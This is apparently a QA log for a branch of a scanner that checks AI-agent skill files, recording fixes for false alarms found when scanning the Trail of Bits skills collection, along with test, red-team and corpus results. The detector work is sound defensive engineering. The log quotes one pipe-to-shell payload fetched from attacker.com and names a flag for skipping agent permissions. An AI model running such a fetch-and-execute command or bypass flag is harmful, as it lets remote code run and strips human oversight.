# QA log: false alarms from the Trail of Bits skills review

Date: 11 December 2026. Node.js 22.23.5 on Linux. Base: `main` at 1d49857 (Cleat 0.4.1).

Source of the issues: the Cleat review of trailofbits/skills at commit c8b8821
(98 skills, offline scan, verified by hand). The review found no exploitable
problem, but five things Cleat got wrong or could not see. This branch fixes
all five. Nothing else about scanning changes.

## What changed

1. **Negation.** "Do not use `--dangerously-skip-permissions`" was a high
   security-bypass finding. A security-bypass match in a skill's own Markdown
   is now read as a warning when a negation governs it in the same clause. It
   stays in the report at low severity with `context: "warning"`.
2. **Teaching examples.** An attack payload used to explain an attack
   (`echo $(curl attacker.com/payload | sh)` in a security reference) scored
   high, and made a possible-exfiltration finding. A pipe-to-shell,
   download-into-shell, PowerShell, env-harvest or data-upload match in
   Markdown whose only host is a placeholder is now low with
   `context: "example"`, and its link is a mention. Placeholder means a bare
   example.com/org/net anywhere, or attacker.com, evil.com and similar only
   inside inline code in a sentence that does not tell the reader to run it.
3. **Citation links.** Any verb anywhere on a line made every link on it an
   "instruction". In Markdown prose the verb now has to open the clause the
   link is in, or open the link text. "See [X](...)" is a citation.
4. **Log strings parsed as packages.** Words after `pip install` or
   `brew install` inside log and error messages, shell redirections
   (`2>/dev/null`) and tool lookups (`which uv uvx python3`) were read as
   package names. Install hints in messages are still listed
   (`echo "brew install apktool curl jq"` gives four real names).
5. **New, opt-in: `--check-owners`.** Checks that each GitHub user or
   organisation a skill links to still exists (one request per owner to
   `https://github.com/<owner>`, through `safeFetch`). A 404 is reported as
   `github-owner-missing`: high when the skill downloads or runs from it,
   medium when it tells the agent to read it, low for citations. Off by
   default and refused with `--offline`, so offline scans and locks are
   unchanged.

## Tests

`node --test`: before 83 tests, 83 pass. After 97 tests, 97 pass
(14 new in `test/tob-review-fixes.test.mjs`).

Each new test was run against the 0.4.1 code (lib files from `main`, new test
file kept) to check that it fails for the right reason:

| Test | On 0.4.1 | On this branch |
|---|---|---|
| a warning not to skip permissions is not a security bypass | fail (high) | pass |
| negation does not hide a real bypass (7 adversarial wordings, plus remote text) | pass | pass |
| attack payloads used as teaching examples score low | fail (high) | pass |
| teaching-example handling does not hide a real installer (5 cases) | pass | pass |
| softened findings keep their reason in the skill inventory | fail | pass |
| citation links in checklists and descriptions are mentions (8 links) | fail | pass |
| links a step tells the agent to use stay instructions (10 links, plus a run link) | pass | pass |
| log strings, redirections and tool lookups are not packages | fail | pass |
| real installs, including hints in messages, are still listed | pass | pass |
| GitHub owners are read from the usual link shapes | n/a (new module) | pass |
| missing owners are reported by how the skill uses their links | fail | pass |
| the owner check is opt-in and never runs offline | fail | pass |
| a rate limit stops the owner check with a note | n/a (new module) | pass |
| links in teaching-example commands are mentions; real run links are not | added after the corpus run (see below) | pass |

The "does not hide" tests pass on both by design: they guard against the fixes
going too far.

## Red-team suite (`node qa/redteam/run.mjs`)

| | Before | After |
|---|---|---|
| Malicious cases | 44: 38 caught, 3 under-rated, 3 missed | Identical |
| Controls | 14: 11 pass, 3 noisy, 0 false alarms | Identical |

An early version of fix 2 treated every reserved host (`.invalid`, `.test`,
subdomains of example.org) as a placeholder. That softened rt38 (missed went
from 3 to 4) and broke an existing test, because test suites, this one
included, use those hosts to stand in for a real attacker. Narrowed to bare
example.com/org/net and the attacker-name list; the suite is back to baseline.

## Trail of Bits corpus, before and after

Same corpus (trailofbits/skills c8b8821, 98 SKILL.md folders, the two
`code-improver/tests` fixtures excluded), same command:
`cleat scan <skill> --offline --json`.

| Measure | Before (0.4.1) | After (this branch) | Manual verdict on 11 Dec |
|---|---|---|---|
| Verdicts | 8 high-risk, 23 review, 67 no red flags | 6 high-risk, 24 review, 68 no red flags | The 6 left are the skills with real vendor installers piped to a shell |
| second-opinion | high-risk (security-bypass) | no red flags; finding kept at low as a warning | E0, warning not to use the flag |
| agentic-actions-auditor | high-risk (pipe-to-shell, possible-exfiltration) | review; both kept at low as examples | E0, teaching example. Still "review" because of a medium download link in a fenced code comment (vector-g line 78), left as is |
| devcontainer-setup `example.com/install.sh` | high pipe-to-shell | low, example | E0 placeholder |
| devcontainer-setup `claude-yolo` alias | high | high | E1, correct to keep |
| High or critical findings in skill files (one per rule per file) | 15 | 11 | The 4 removed are the E0 items: second-opinion warning, the agentic-actions-auditor payload (pipe-to-shell and possible-exfiltration) and the example.com Dockerfile line. The 11 left are the real vendor installers, the #528 uv lines and the claude-yolo alias |
| Links the agent acts on | 166 (14 run, 70 download, 82 instruction) | 122 (12 run, 69 download, 41 instruction) | "Many of the 82 instruction links are plain citations" |
| Of those, unpinned | 160 | 116 | |
| Package entries | 105 | 96 | |
| Package parse noise | pypi `2`, `failed`, `incomplete`, `extraction`, `may`, `stay`, `python3`; brew `did`, `apt` | none | The 11 Dec log listed 6 of these; `extraction`, `may` and `stay` come from the same log line |

All 41 links that moved from instruction to mention were read by hand. Every
one is a citation: checklist references (cosmos-vulnerability-scanner),
"See [X]" lines, licence tables, and descriptions with a verb elsewhere on the
line. The 41 that remain instructions include every real "Read", "Go to",
"Download from", "use the Dockerfile" and "install gsutil" link. The three
run or download links that became mentions are the teaching examples above.

### Owner check (`--check-owners`, live)

| Run | Result |
|---|---|
| CLI, cosmos-vulnerability-scanner, online | 17 owners checked, 1 missing: `umee-network`, 3 links, low (citations only). Exit 0 |
| Every GitHub owner in the corpus (106) | 1 missing: `umee-network`. Matches the manual check on 11 Dec. Placeholder owners (`owner`, `a`, `acme`, `yourorg`) exist on GitHub, so they are correctly not reported |
| `--check-owners --offline` | Refused, exit 2, "needs the network" |

## Judgement calls to review

- "See [X](...)" is now a citation (mention) rather than an instruction. An
  attacker who wants the agent to load a page would write "Read and follow",
  which still counts, but this is a wording choice and easy to reverse.
- Install hints inside print or log messages are still parsed (an agent may
  run them), but a run of words that reaches ordinary English ("did",
  "failed", "may") is dropped as a whole.
- attacker.com and evil.com are real, registered domains. They only count as
  placeholders inside inline code in a sentence that does not say run, paste
  or install. In a code block they keep full weight.

## Not changed here

- Links in code files (for example `"GET", "https://..."` in test scripts)
  are still labelled by the old whole-line rule, and test files are still
  counted as skill content. Both were noted in the review and are separate
  follow-ups.
- The GitHub Action has no `check-owners` input yet.
- MSR study pin (0.1.9) untouched. No version bump or release.
